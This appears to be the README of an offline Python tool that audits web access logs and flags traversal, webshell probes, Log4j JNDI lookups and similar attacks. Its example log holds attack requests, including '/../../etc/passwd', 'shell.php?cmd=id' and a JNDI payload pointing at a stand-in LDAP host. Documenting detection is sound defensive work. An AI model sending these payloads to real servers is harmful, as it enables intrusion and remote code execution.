# accesslog-audit

`accesslog-audit` is an offline Python CLI that audits web access logs. It detects traversal, injection, webshell probes, SSRF attempts, scanner user agents, suspicious methods, and abusive clients. Version **0.2.0**.

It reads local files only. It never edits configuration, runs external tools, or contacts the network.

## What it checks

- Parses Apache/Nginx common and combined log lines, plus JSON-lines access logs (auto-detected).
- **high** – `path_traversal`, `injection_attempt`, `log4j_jndi`, and `webshell_probe`.
- **medium** – `sensitive_path`, `scanner_user_agent`, `suspicious_method`, and `ssrf_attempt` (cloud metadata endpoints and URL parameters).
- **low** – `server_error_burst` when a client exceeds `--max-5xx` (default 10), plus high 404 and 401/403 thresholds.
- Per-client summary with rule counts, text, JSON, and SARIF output.

Malformed or unreadable records are counted and reported, not raised as errors.

## Input formats

Apache/Nginx combined format and JSON-lines logs with common fields such as `remote_addr`/`client_ip`, `request`/`method`/`uri`, `status`, and `http_user_agent`. JSON lines are detected automatically when the first non-empty line starts with `{`.

## Install

Python 3.10 or newer is required. There are no runtime dependencies.

```bash
python -m pip install .
```

For development:

```bash
python -m pip install -e ".[dev]"
```

## Usage

```bash
accesslog-audit access.log
accesslog-audit access.jsonl --max-5xx 5 --fail-on high
accesslog-audit access.log --min-severity medium --format sarif
accesslog-audit access.log --ignore log4j_jndi --write-baseline web-baseline.json
python -m accesslog_audit access.log
```

### Common CI gate options

| Option | Meaning |
| --- | --- |
| `--format {text,json,sarif}` | Output format (default: `text`). `--json` is kept as an alias for `--format json`. |
| `--min-severity {low,medium,high}` | Only report findings at or above this severity (default: `low`). |
| `--fail-on {any,high,medium,low}` | Exit with status 1 when a remaining finding meets the threshold (`--fail-on-findings` is an alias for `--fail-on any`). |
| `--ignore RULE[,RULE]` | Drop findings whose rule matches the comma-separated names or glob patterns. |
| `--baseline FILE` | Hide findings whose fingerprint exists in a baseline JSON file. |
| `--write-baseline FILE` | Write the current finding fingerprints to FILE and exit 0. |
| `--version` | Print the version. |

Exit codes: `0` for a completed scan with no failing condition, `1` when a `--fail-on` condition is met by findings that remain after ignore, baseline, and severity filtering, and `2` when no input file could be read or the baseline file is invalid. Unreadable files produce warnings on stderr and entries in `errors`. `--write-baseline` always exits `0` after a successful scan.

Baseline entries store a truncated SHA-256 fingerprint of each finding, computed from stable fields only (rule, message, source, and similar values) and ignoring volatile fields such as line numbers, counts, examples, and timestamps. To refresh an accepted-risk baseline:

```bash
accesslog-audit access.log --write-baseline baseline.json
accesslog-audit access.log --baseline baseline.json --fail-on any --format sarif > report.sarif
```

### Real output example

Input `access.log`:

```text
203.0.113.20 - - [18/Dec/2026:00:00:01 +0000] "GET /../../etc/passwd HTTP/1.1" 400 0 "-" "curl/8.0"
203.0.113.21 - - [18/Dec/2026:00:00:02 +0000] "GET /shell.php?cmd=id HTTP/1.1" 200 120 "-" "Mozilla/5.0"
203.0.113.22 - - [18/Dec/2026:00:00:03 +0000] "GET /?q=${jndi:ldap://203.0.113.9/a} HTTP/1.1" 404 0 "-" "Mozilla/5.0"
```

Command:

```bash
accesslog-audit access.log
```

Output:

```text
Scanned 1 file(s): 3 request(s), 0 malformed line(s), 3 client(s), 3 flagged.
Findings (5):
  [HIGH] 203.0.113.20 path_traversal: request paths contain directory traversal sequences examples=/../../etc/passwd
  [HIGH] 203.0.113.21 webshell_probe: request matches a webshell or command parameter marker examples=/shell.php?cmd=id
  [HIGH] 203.0.113.22 log4j_jndi: request contains a Log4j JNDI lookup payload examples=/?q=${jndi:ldap://203.0.113.9/a}
  [MEDIUM] 203.0.113.20 sensitive_path: request paths target common sensitive files or admin panels examples=/../../etc/passwd
  [MEDIUM] 203.0.113.21 sensitive_path: request paths target common sensitive files or admin panels examples=/shell.php?cmd=id
Clients:
  203.0.113.20: requests=1 4xx=1 5xx=0 404=0 auth_failures=0 flagged=yes
  203.0.113.21: requests=1 4xx=0 5xx=0 404=0 auth_failures=0 flagged=yes
  203.0.113.22: requests=1 4xx=1 5xx=0 404=1 auth_failures=0 flagged=yes
```

## Tests and CI

```bash
ruff format --check .
ruff check .
mypy src
pytest -q --cov=accesslog_audit --cov-branch --cov-fail-under=90
python -m build
```

The GitHub Actions workflow runs the same checks on Python 3.10, 3.11, and 3.12 and enforces 90% branch coverage. Tests cover parsers, analyzers, CLI behavior, gate and baseline logic, corrupt input, and seeded fuzz cases.

## Honest limits

- Threshold checks aggregate the whole input per client and do not respect time windows.
- JSON log field names are matched heuristically; logs with unusual schemas may be counted as malformed.
- URL-encoded payloads are inspected after one decoding pass.
- Detection is heuristic and meant to speed up human review; it is not a compliance certification or a replacement for reading the configuration.
